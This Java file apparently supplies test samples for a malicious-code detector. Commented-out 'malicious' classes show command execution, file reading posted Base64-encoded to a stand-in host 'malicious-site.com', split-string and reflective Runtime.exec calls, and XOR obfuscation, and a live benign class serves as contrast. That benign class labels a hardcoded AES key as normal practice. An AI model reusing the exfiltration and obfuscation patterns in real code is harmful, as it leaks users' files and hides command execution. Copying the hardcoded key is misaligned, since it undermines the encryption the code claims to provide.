//================MALICIOUS2 EXAMPLE....===================

// import java.io.FileOutputStream;
// import java.net.Socket;

// public class TestComponent {

//     // =======================
//     // TYPE 1 (Direct Sensitive)
//     // =======================

//     public void directCommandExec() throws Exception {
//         Runtime.getRuntime().exec("calc");
//     }

//     public void directFileWrite() throws Exception {
//         FileOutputStream fos = new FileOutputStream("test.txt");
//         fos.write("Hello".getBytes());
//         fos.close();
//     }

//     public void directNetwork() throws Exception {
//         Socket socket = new Socket("google.com", 80);
//         socket.close();
//     }

//     // =======================
//     // TYPE 2 (Parameter Dependent)
//     // =======================

//     public void wrapperCommand(String cmd) throws Exception {
//         Runtime.getRuntime().exec(cmd);
//     }

//     public void wrapperFileWrite(String fileName) throws Exception {
//         FileOutputStream fos = new FileOutputStream(fileName);
//         fos.write("Data".getBytes());
//         fos.close();
//     }

//     public void wrapperNetwork(String host) throws Exception {
//         Socket socket = new Socket(host, 80);
//         socket.close();
//     }

//     // =======================
//     // TYPE 3 (Safe Methods)
//     // =======================

//     public void safeMethod1() {
//         System.out.println("Safe method");
//     }

//     public int add(int a, int b) {
//         return a + b;
//     }

//     public String greet(String name) {
//         return "Hello " + name;
//     }

//     // =======================
// // CRYPTO TYPE1
// // =======================

// public void directCrypto() throws Exception {
//     java.security.MessageDigest md =
//             java.security.MessageDigest.getInstance("MD5");
//     md.digest("data".getBytes());
// }

// // =======================
// // REFLECTION TYPE1
// // =======================

// public void directReflection() throws Exception {
//     Class.forName("java.lang.Runtime");
// }

// // =======================
// // CRYPTO TYPE2
// // =======================

// public void wrapperCrypto(String algo) throws Exception {
//     java.security.MessageDigest.getInstance(algo);
// }
// }


// ================MALICIOUS2 EXAMPLE....===================
// package test.malicious;

// import java.io.*;
// import java.net.*;
// import java.util.Base64;
// import java.lang.reflect.Method;

// public class MaliciousDemoShowcase {

//     // 1️⃣ Command Execution
//     public void executeSystemCommand() throws Exception {
//         Runtime.getRuntime().exec("cmd /c echo MaliciousExecution");
//     }

//     // 2️⃣ External Network Communication
//     public void connectExternalServer() throws Exception {
//         Socket socket = new Socket("8.8.8.8", 80);
//         OutputStream out = socket.getOutputStream();
//         out.write("SensitiveData".getBytes());
//         socket.close();
//     }

//     // 3️⃣ File Read & Exfiltration
//     public void exfiltrateFile() throws Exception {
//         BufferedReader br =
//                 new BufferedReader(new FileReader("secret.txt"));
//         String data = br.readLine();
//         br.close();

//         String encoded =
//                 Base64.getEncoder().encodeToString(data.getBytes());

//         URL url = new URL("http://malicious-site.com");
//         HttpURLConnection conn =
//                 (HttpURLConnection) url.openConnection();
//         conn.setDoOutput(true);
//         conn.getOutputStream().write(encoded.getBytes());
//     }

//     // 4️⃣ Obfuscated Command
//     public void obfuscatedExecution() throws Exception {
//         String part1 = "c";
//         String part2 = "md";
//         String cmd = part1 + part2;
//         Runtime.getRuntime().exec(cmd + " /c dir");
//     }

//     // 5️⃣ Reflection Abuse
//     public void reflectiveInvocation() throws Exception {
//         Class<?> clazz =
//                 Class.forName("java.lang.Runtime");
//         Method method =
//                 clazz.getMethod("getRuntime");
//         Object runtime =
//                 method.invoke(null);

//         Method execMethod =
//                 clazz.getMethod("exec", String.class);
//         execMethod.invoke(runtime, "calc");
//     }

//     // 6️⃣ Data Encoding
//     public void encodePayload() {
//         String payload = "attack_payload";
//         Base64.getEncoder()
//               .encodeToString(payload.getBytes());
//     }

//     // 7️⃣ XOR Obfuscation Example
//     public void xorObfuscation() {
//         String data = "hidden";
//         char key = 5;
//         String result = "";

//         for (char c : data.toCharArray()) {
//             result += (char)(c ^ key);
//         }

//         System.out.println(result);
//     }
// }

// ============================BENIGN CODE EXAMPLE=======================
package test.benign;

import java.io.*;
import java.net.*;
import java.security.MessageDigest;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import java.lang.reflect.Method;
import java.util.Base64;

public class BenignDemoShowcase {

    // 1️⃣ File Writing (normal logging)
    public void writeLog() throws Exception {
        FileWriter fw = new FileWriter("app.log");
        fw.write("Application started successfully.");
        fw.close();
    }

    // 2️⃣ File Reading (config file)
    public void readConfig() throws Exception {
        BufferedReader br =
                new BufferedReader(new FileReader("config.txt"));
        br.readLine();
        br.close();
    }

    // 3️⃣ Localhost Network Connection
    public void connectLocalhost() throws Exception {
        Socket socket = new Socket("127.0.0.1", 8080);
        socket.close();
    }

    // 4️⃣ SHA-256 Hashing (normal password hashing)
    public void hashPassword() throws Exception {
        MessageDigest md =
                MessageDigest.getInstance("SHA-256");
        md.digest("password123".getBytes());
    }

    // 5️⃣ AES Encryption (configuration encryption)
    public void encryptConfig() throws Exception {
        SecretKeySpec key =
                new SecretKeySpec("1234567890123456".getBytes(), "AES");

        Cipher cipher = Cipher.getInstance("AES");
        cipher.init(Cipher.ENCRYPT_MODE, key);
        cipher.doFinal("safeConfiguration".getBytes());
    }

    // 6️⃣ Safe Reflection (utility usage)
    public void reflectionExample() throws Exception {
        Class<?> clazz = Class.forName("java.lang.String");
        Method method = clazz.getMethod("toUpperCase");
        method.invoke("safe");
    }

    // 7️⃣ Base64 Encoding (normal encoding)
    public void encodeData() {
        Base64.getEncoder()
              .encodeToString("applicationData".getBytes());
    }

    // 8️⃣ Utility Math
    public int calculateSum(int a, int b) {
        return a + b;
    }

    // 9️⃣ Simple Loop Example
    public void printNumbers() {
        for (int i = 1; i <= 5; i++) {
            System.out.println("Number: " + i);
        }
    }
}